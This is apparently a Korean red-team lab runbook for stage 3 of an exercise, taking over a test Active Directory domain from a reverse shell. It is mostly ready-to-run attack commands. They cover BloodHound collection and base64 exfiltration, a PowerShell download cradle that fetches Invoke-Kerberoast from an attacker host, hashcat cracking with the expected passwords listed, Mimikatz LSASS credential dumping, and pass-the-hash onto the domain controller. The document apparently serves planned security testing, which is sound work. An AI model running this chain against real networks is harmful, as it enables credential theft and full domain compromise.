# 3단계 — AD 장악 · 횡이동

> 2단계 SKY-PC01 리버스셸에서 시작. AD 정찰 → Kerberoasting → 크랙 → 권한 상승 → DA 획득.

## 사전 준비 (Kali)

```bash
# 도구 준비 (SKY-PC01에 전송할 것들)
ls /opt/skylogis-attack-tools/
# → SharpHound.exe, mimikatz.exe
# 리버스셸 또는 C2 HTTP로 PC에 전송
```

---

## STEP 1 — AD 정찰 (SKY-PC01 리버스셸)

```
# A3-01: BloodHound 수집
# (사전에 SharpHound.exe를 PC에 전송해둔 상태)
.\SharpHound.exe -c All --outputdirectory C:\Users\Public\BloodHound
```

```
# 결과 확인
dir C:\Users\Public\BloodHound\*.zip
```

ZIP 파일을 Kali로 전송 (base64 인코딩 또는 C2 HTTP):
```
# 방법 1: base64
[Convert]::ToBase64String([IO.File]::ReadAllBytes("C:\Users\Public\BloodHound\<파일명>.zip"))
# Kali에서 디코딩: echo '<붙여넣기>' | base64 -d > bloodhound.zip
```

---

## STEP 2 — BloodHound 분석 (Kali)

```bash
# neo4j + BloodHound 기동
sudo neo4j start
bloodhound
# GUI에서 Upload Data → ZIP 임포트
```

**확인할 쿼리:**
- Shortest Path to Domain Admins
- Kerberoastable Users
- `EMP-011` → `GG_ITOps` → 로컬 Administrators (D-35) 경로 확인

---

## STEP 3 — Kerberoasting (SKY-PC01 리버스셸)

```
# A3-03: Invoke-Kerberoast로 TGS 요청 (PowerShell, IEX 다운로드 크래들)
IEX (New-Object Net.WebClient).DownloadString('http://10.30.10.20:8888/Invoke-Kerberoast.ps1')
Invoke-Kerberoast -OutputFormat Hashcat | Select-Object -ExpandProperty Hash | Out-File C:\Users\Public\tgs.txt
```

```
# 결과 확인
type C:\Users\Public\tgs.txt
# → Kali로 전송 (base64 또는 셸 출력 복사)
```

**기대 결과:**
- `EMP-011` (SPN: `HTTP/sky-test01.skylogis.local`) → RC4
- `svc_backup` (SPN: `backup/SKY-DC01.skylogis.local`) → RC4

---

## STEP 4 — 오프라인 크랙 (Kali)

```bash
# A3-04: hashcat으로 TGS 크랙
hashcat -m 13100 /tmp/tgs.txt /usr/share/wordlists/rockyou.txt \
  --force --potfile-disable -o /tmp/cracked.txt
```

```bash
# 결과 확인
cat /tmp/cracked.txt
```

**기대 결과:**
| 계정 | 비밀번호 | 비고 |
| --- | --- | --- |
| `EMP-011` | `Password1` | rockyou 상위, 크랙 성공 |
| `svc_backup` | `Qwerty123` | rockyou 상위, 크랙 성공 |

---

## STEP 5 — 권한 상승 (SKY-PC01 리버스셸)

```
# A3-05a: EMP-011로 runas (GG_ITOps → 로컬 Administrators, D-35)
runas /user:SKYLOGIS\EMP-011 cmd.exe
# 비밀번호: <accounts-registry.md §1.2: EMP-011>
```

새 CMD 창(관리자)에서:

```
# A3-05b: Mimikatz LSASS 덤프
mimikatz.exe
privilege::debug
sekurlsa::logonpasswords
```

**확인할 것:** `svc_backup`의 NTLM 해시, `Administrator` 해시 등.

---

## STEP 6 — Pass-the-Hash 횡이동 (SKY-PC01 → SKY-DC01)

```
# A3-06: Mimikatz PtH
sekurlsa::pth /user:svc_backup /domain:skylogis.local /ntlm:<해시>
```

PtH 세션에서 DC 접근 확인:

```
# DC 접근 테스트
dir \\SKY-DC01\C$
whoami
```

---

## 완료 체크리스트

- [ ] SharpHound 수집 + BloodHound 분석
- [ ] Kerberoasting: EMP-011, svc_backup TGS 획득
- [ ] hashcat 크랙: 두 계정 비밀번호 확보
- [ ] EMP-011 runas → 로컬 관리자 권한 획득
- [ ] Mimikatz LSASS 덤프 → NTLM 해시 확보
- [ ] PtH로 SKY-DC01 접근 성공 (DA 세션)
- [ ] 시각 기록 (각 행위 ID별 UTC 타임스탬프)
- [ ] 크랙 결과·해시 파일은 레포에 커밋하지 않는다
